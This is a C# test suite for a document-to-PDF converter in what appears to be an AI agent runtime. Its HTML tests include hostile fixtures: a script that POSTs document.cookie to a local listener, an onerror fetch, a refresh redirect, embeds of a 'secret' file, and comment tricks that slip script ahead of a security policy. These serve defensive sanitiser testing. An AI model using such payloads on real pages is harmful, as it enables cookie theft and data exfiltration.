using System.Diagnostics;
using System.IO.Compression;
using System.Text;
using Newtonsoft.Json;
using Omnipotent.Services.Demiurge;

namespace Omnipotent.Tests.Demiurge;

/// <summary>Any document to PDF. The page is built here and printed by a real Chromium where this machine has one (Edge).</summary>
[Collection("DemiurgeSerial")]
public class StewardDocumentPrinterTests
{
    private static string Page(string path, string content, bool landscape = false) =>
        StewardDocumentPrinter.PageFor(path, new MemoryStream(Encoding.UTF8.GetBytes(content)), landscape)!;

    [Fact]
    public void Markdown_BecomesAPage_WithItsPicturesFoundBesideIt()
    {
        string page = Page("reports/q 4/summary.md", "# Title & more\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n- one\n- two\n\n![chart](chart.png)\n\n```\nx < y\n```", landscape: true);
        Assert.Contains("<base href=\"file:///project/reports/q%204/\">", page);
        Assert.Contains("Title &amp; more</h1>", page);
        Assert.Contains("<table>", page);
        Assert.Contains("<li>one</li>", page);
        Assert.Contains("src=\"chart.png\"", page);
        Assert.Contains("x &lt; y", page);
        Assert.Contains("A4 landscape", page);
    }

    [Fact]
    public void OtherFiles_AreShownAsTheyAre_OrRefusedWithAReason()
    {
        Assert.Contains("a &lt;b&gt;\n  c", Page("notes.txt", "a <b>\n  c").Replace("\r\n", "\n"));
        Assert.Contains("src=\"file:///project/a%23b.png\"", Page("a#b.png", ""));
        Assert.Contains("Supported", Assert.Throws<NotSupportedException>(() => Page("sheet.xlsx", "x")).Message);
        Assert.Contains("not text", Assert.Throws<NotSupportedException>(() => Page("data.bin", "a\0b")).Message);
        Assert.Contains("not a readable .docx", Assert.Throws<NotSupportedException>(() => Page("a.docx", "nonsense")).Message);
    }

    private const string Ns = "xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\" xmlns:r=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships\" xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\"";
    private const string Pixel = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

    private static byte[] Docx()
    {
        var bytes = new MemoryStream();
        using (var zip = new ZipArchive(bytes, ZipArchiveMode.Create, leaveOpen: true))
        {
            void Add(string name, string text) { using var w = new StreamWriter(zip.CreateEntry(name).Open()); w.Write(text); }
            static string P(string text, string properties = "") => $"<w:p><w:pPr>{properties}</w:pPr><w:r><w:t xml:space=\"preserve\">{text}</w:t></w:r></w:p>";
            static string Item(string text, int num, int level) => P(text, $"<w:numPr><w:ilvl w:val=\"{level}\"/><w:numId w:val=\"{num}\"/></w:numPr>");
            Add("word/document.xml", $"<w:document {Ns}><w:body>" + P("Annual report", "<w:pStyle w:val=\"berschrift1\"/>")
                + "<w:p><w:r><w:t xml:space=\"preserve\">Plain </w:t></w:r><w:r><w:rPr><w:b/><w:i w:val=\"0\"/><w:color w:val=\"FF0000\"/></w:rPr><w:t>bold &amp; red</w:t></w:r>"
                + "<w:del><w:r><w:delText>gone</w:delText></w:r></w:del><w:hyperlink r:id=\"r1\"><w:r><w:t>a link</w:t></w:r></w:hyperlink><w:hyperlink r:id=\"r3\"><w:r><w:t>no link</w:t></w:r></w:hyperlink></w:p>"
                + Item("first", 1, 0) + Item("inner", 2, 1) + Item("second", 1, 0) + P("after the list")
                + "<w:tbl><w:tr><w:tc><w:tcPr><w:gridSpan w:val=\"2\"/></w:tcPr>" + P("wide") + "</w:tc></w:tr><w:tr><w:tc>" + P("left") + "</w:tc><w:tc>" + P("right") + "</w:tc></w:tr></w:tbl>"
                + "<w:p><w:r><w:drawing><a:blip r:embed=\"r2\"/></w:drawing></w:r></w:p></w:body></w:document>");
            Add("word/_rels/document.xml.rels", "<Relationships><Relationship Id=\"r1\" Target=\"https://example.com/?a=1&amp;b=2\"/><Relationship Id=\"r2\" Target=\"media/image1.png\"/><Relationship Id=\"r3\" Target=\"javascript:x\"/></Relationships>");
            Add("word/styles.xml", $"<w:styles {Ns}><w:style w:styleId=\"berschrift1\"><w:name w:val=\"heading 1\"/></w:style></w:styles>");
            Add("word/numbering.xml", $"<w:numbering {Ns}><w:abstractNum w:abstractNumId=\"5\"><w:lvl w:ilvl=\"0\"><w:numFmt w:val=\"decimal\"/></w:lvl></w:abstractNum>"
                + "<w:abstractNum w:abstractNumId=\"6\"><w:lvl w:ilvl=\"1\"><w:numFmt w:val=\"bullet\"/></w:lvl></w:abstractNum>"
                + "<w:num w:numId=\"1\"><w:abstractNumId w:val=\"5\"/></w:num><w:num w:numId=\"2\"><w:abstractNumId w:val=\"6\"/></w:num></w:numbering>");
            using var image = zip.CreateEntry("word/media/image1.png").Open();
            image.Write(Convert.FromBase64String(Pixel));
        }
        return bytes.ToArray();
    }

    [Fact]
    public void Word_KeepsHeadingsEmphasisListsTablesLinksAndPictures()
    {
        string page = StewardDocumentPrinter.PageFor("a.docx", new MemoryStream(Docx()), false)!;
        Assert.Contains("<h1>Annual report</h1>", page);
        Assert.Contains("<p>Plain <span style=\"color:#FF0000;\"><strong>bold &amp; red</strong></span><a href=\"https://example.com/?a=1&amp;b=2\">a link</a>no link</p>", page);
        Assert.DoesNotContain("gone", page);
        Assert.DoesNotContain("javascript", page);
        Assert.Contains("<ol><li>first<ul><li>inner</li></ul></li><li>second</li></ol><p>after the list</p>", page);
        Assert.Contains("<td colspan=\"2\"><p>wide</p>", page);
        Assert.Contains("data:image/png;base64," + Pixel, page);
    }

    [Fact]
    public void Command_PrintsBesideTheVisibleBrowser_AndQuotesTheAddress()
    {
        string command = StewardDocumentPrinter.PrintCommand("/agent-runtime/print/x", StewardDocumentPrinter.UrlOf("it's/a b.html"));
        Assert.DoesNotContain('\r', command);
        Assert.Contains("'file:///project/it%27s/a%20b.html'", command);
        Assert.Contains("--print-to-pdf='/agent-runtime/print/x/out.pdf'", command);
    }

    [Fact]
    public async Task TheTool_WritesThePdfIntoTheSharedFiles_AndCleansUp()
    {
        var (tools, steward) = StewardToolOutputTests.NewTools();
        tools.Files = new StewardFileStore(StewardFileStore.CreateDefaultOptions(minimumFreeDiskBytes: 0));
        await tools.Files.WriteTextAsync(steward, "docs/plan.md", "# Plan\n\ntext", StewardFileActor.System);
        string? command = null;
        tools.RunInComputerAsync = (c, _, _) =>
        {
            command = c;
            string id = System.Text.RegularExpressions.Regex.Match(c, @"/agent-runtime/print/(\w+)/out\.pdf").Groups[1].Value;
            string folder = StewardAgentRuntime.HostPath(steward, "commander", "print", id);
            Assert.Contains("Plan</h1>", File.ReadAllText(Path.Combine(folder, "page.html")));
            File.WriteAllText(Path.Combine(folder, "out.pdf"), "%PDF-1.7 pretend");
            return Task.FromResult(new CommanderToolResult("PDF_READY"));
        };
        var result = await tools.DispatchAsync("convert_to_pdf", JsonConvert.SerializeObject(new { path = "docs/plan.md" }), default);
        Assert.True(result.Succeeded, result.ResultText);
        Assert.Contains("docs/plan.pdf", result.ResultText);
        Assert.Equal("application/pdf", tools.Files.Stat(steward, "docs/plan.pdf")!.MimeType);
        Assert.Empty(Directory.GetDirectories(StewardAgentRuntime.HostPath(steward, "commander", "print")));

        tools.RunInComputerAsync = (_, _, _) => Task.FromResult(new CommanderToolResult("The browser printed nothing") { Succeeded = false });
        result = await tools.DispatchAsync("convert_to_pdf", JsonConvert.SerializeObject(new { path = "docs/plan.md", destination = "out/x" }), default);
        Assert.False(result.Succeeded);
        Assert.Contains("printed nothing", result.ResultText);
        Assert.Null(tools.Files.Stat(steward, "out/x.pdf"));
        Assert.False((await tools.DispatchAsync("convert_to_pdf", JsonConvert.SerializeObject(new { path = "docs/none.md" }), default)).Succeeded);
    }

    [WindowsFact]
    public async Task ARealBrowser_PrintsThePages()
    {
        string edge = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86), @"Microsoft\Edge\Application\msedge.exe");
        if (!File.Exists(edge)) return;
        string folder = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "omni-print-" + Guid.NewGuid().ToString("N"))).FullName;
        try
        {
            var pages = new Dictionary<string, string>
            {
                ["word"] = StewardDocumentPrinter.PageFor("a.docx", new MemoryStream(Docx()), false)!,
                ["markdown"] = Page("a.md", "# Überschrift 😀\n\n" + string.Join("\n\n", Enumerable.Range(1, 80).Select(i => $"Paragraph {i} with **bold** and `code`."))
                    + "\n\n| Name | Value |\n|---|---|\n| one | 1 |\n", landscape: true),
            };
            foreach (var (name, page) in pages)
            {
                string html = Path.Combine(folder, name + ".html"), pdf = Path.Combine(folder, name + ".pdf");
                await File.WriteAllTextAsync(html, page);
                await PrintAsync(edge, folder, html, pdf);
                byte[] bytes = await File.ReadAllBytesAsync(pdf);
                Assert.True(bytes.AsSpan().StartsWith("%PDF-"u8));
                if (Environment.GetEnvironmentVariable("OMNI_KEEP_PRINTS") is { Length: > 0 } keep) File.Copy(pdf, Path.Combine(keep, name + ".pdf"), true);
            }
        }
        finally { for (int i = 0; i < 20 && Directory.Exists(folder); i++) try { Directory.Delete(folder, true); } catch { await Task.Delay(200); } }
    }

    private static async Task PrintAsync(string edge, string folder, string html, string pdf, params string[] more)
    {
        var info = new ProcessStartInfo(edge) { UseShellExecute = false, CreateNoWindow = true };
        foreach (string argument in StewardDocumentPrinter.BrowserFlags.Split(' ').Concat(more)
            .Concat(new[] { "--user-data-dir=" + Path.Combine(folder, "profile"), "--print-to-pdf=" + pdf, new Uri(html).AbsoluteUri })) info.ArgumentList.Add(argument);
        using var browser = Process.Start(info)!;
        await browser.WaitForExitAsync().WaitAsync(TimeSpan.FromSeconds(90));
    }

    [Fact]
    public void Html_KeepsItsLookAndLosesItsPowers()
    {
        string page = Page("site/a b/index.html", "<!-- made by x -->\n<!DOCTYPE html>\n<html><head><META HTTP-EQUIV=refresh content='0;url=/x'></head><body>text</body></html>");
        Assert.StartsWith("<!DOCTYPE html><meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\"", page);
        Assert.Contains("script-src 'none'", page);
        Assert.Contains("<base href=\"file:///project/site/a%20b/\">", page);
        Assert.DoesNotContain("HTTP-EQUIV", page);
        Assert.Contains("<body>text</body>", page);
        // A comment that ends sooner than it looks may not carry a script in front of the rules.
        foreach (string trick in new[] { "<!--><script>x()</script>--><!doctype html>", "<!--a--!><script>x()</script>--><!doctype html>", "<?a><script>x()</script><!doctype html>" })
            Assert.True(Page("a.html", trick) is var tricked && tricked.IndexOf("Content-Security-Policy", StringComparison.Ordinal) < tricked.IndexOf("<script", StringComparison.Ordinal));
        Assert.Single(System.Text.RegularExpressions.Regex.Matches(Page("a.html", "<base href='https://example.com/'><p>x"), "<base"));
        Assert.Contains("A4 landscape", Page("a.html", "<p>x", landscape: true));

        byte[] latin = Encoding.Latin1.GetBytes("<meta charset=iso-8859-1><p>Gr\u00fc\u00dfe"), untold = Encoding.Latin1.GetBytes("<p>Gr\u00fc\u00dfe");
        foreach (byte[] bytes in new[] { latin, untold, Encoding.UTF8.GetBytes("<p>Gr\u00fc\u00dfe"), Encoding.Unicode.GetPreamble().Concat(Encoding.Unicode.GetBytes("<p>Gr\u00fc\u00dfe")).ToArray() })
            Assert.Contains("Gr\u00fc\u00dfe", StewardDocumentPrinter.PageFor("a.html", new MemoryStream(bytes), false));
    }

    [Fact]
    public void Markdown_ShowsHtmlAsText_ButKeepsLineBreaks()
    {
        string page = Page("a.md", "Hi <script>x()</script>\n\n<iframe src=/project/a></iframe>\n\n| a |\n|---|\n| b<br>c |\n\n`<br>`");
        Assert.DoesNotContain("<script", page);
        Assert.DoesNotContain("<iframe", page);
        Assert.Contains("b<br>c", page);
        Assert.Contains("<code>&lt;br&gt;</code>", page);
    }

    /// <summary>The same page is printed with and without the rules, by the browser itself: only without them does it run
    /// its script, show another file and call out.</summary>
    [WindowsFact]
    public async Task ARealBrowser_RunsNothingAndCallsNobody_YetShowsPicturesAndStyles()
    {
        string edge = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86), @"Microsoft\Edge\Application\msedge.exe");
        if (!File.Exists(edge)) return;
        string folder = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "omni-print-" + Guid.NewGuid().ToString("N"))).FullName;
        var listener = new System.Net.Sockets.TcpListener(System.Net.IPAddress.Loopback, 0);
        listener.Start();
        int port = ((System.Net.IPEndPoint)listener.LocalEndpoint).Port;
        var calls = new System.Collections.Concurrent.ConcurrentQueue<string>();
        _ = Task.Run(async () =>
        {
            while (true)
            {
                var client = await listener.AcceptTcpClientAsync();
                _ = Task.Run(async () =>
                {
                    using (client)
                    {
                        var stream = client.GetStream();
                        var buffer = new byte[4096];
                        int read = await stream.ReadAsync(buffer);
                        if (read > 0) calls.Enqueue(Encoding.ASCII.GetString(buffer, 0, read).Split('\r')[0]);
                        await stream.WriteAsync("HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"u8.ToArray());
                    }
                });
            }
        });
        try
        {
            await File.WriteAllBytesAsync(Path.Combine(folder, "own.png"), Convert.FromBase64String(Pixel));
            await File.WriteAllTextAsync(Path.Combine(folder, "own.css"), ".next { break-before: page; }");
            await File.WriteAllTextAsync(Path.Combine(folder, "secret.html"), $"<img src='data:image/png;base64,{Pixel}'>");
            string home = new Uri(folder + Path.DirectorySeparatorChar).AbsoluteUri, outside = $"http://127.0.0.1:{port}";
            string acting = $$"""
                <!doctype html><html><head><base href="{{home}}"><link rel="stylesheet" href="own.css"><link rel="stylesheet" href="{{outside}}/style"></head>
                <body><p>one</p><p class="next">two</p><img src="own.png" width="50" height="50"><img alt="" src="{{outside}}/picture" onerror="fetch('{{outside}}/handler')">
                <iframe src="secret.html"></iframe><object data="secret.html"></object><embed src="{{outside}}/embed">
                <script>
                  for (let i = 0; i < 3; i++) document.body.insertAdjacentHTML('beforeend', '<p class="next">by script</p>');
                  fetch('{{outside}}/script', { method: 'POST', body: document.cookie });
                </script></body></html>
                """;
            string leaving = $"<!doctype html><meta http-equiv=\"refresh\" content=\"0;url={outside}/left\"><p>stay</p>";

            async Task<(int Pages, int Pictures)> Print(string name, string page, params string[] flags)
            {
                string html = Path.Combine(folder, name + ".html"), pdf = Path.Combine(folder, name + ".pdf");
                await File.WriteAllTextAsync(html, page);
                await PrintAsync(edge, folder, html, pdf, flags);
                string text = Encoding.Latin1.GetString(await File.ReadAllBytesAsync(pdf));
                return (System.Text.RegularExpressions.Regex.Matches(text, @"/Type\s*/Page\b").Count, System.Text.RegularExpressions.Regex.Matches(text, @"/Subtype\s*/Image\b").Count);
            }

            int own = (await Print("own", Page("a.html", $"<base href='{home}'><img src='own.png' width=50 height=50>"))).Pictures;
            Assert.True(own > 0);
            var (pages, pictures) = await Print("guarded", Page("a.html", acting));
            await Print("staying", Page("a.html", leaving));
            Assert.Empty(calls);
            Assert.Equal(2, pages); // its own style sheet worked, its script did not
            Assert.Equal(own, pictures); // its own picture, and none from the other file

            var free = await Print("free", acting);
            await Print("gone", leaving);
            Assert.Equal(5, free.Pages);
            Assert.True(free.Pictures > own, $"{free.Pictures} pictures");
            foreach (string call in new[] { "/style", "/picture", "/script", "/left" }) Assert.Contains(calls, c => c.Contains(call));
        }
        finally
        {
            listener.Stop();
            for (int i = 0; i < 20 && Directory.Exists(folder); i++) try { Directory.Delete(folder, true); } catch { await Task.Delay(200); }
        }
    }
}
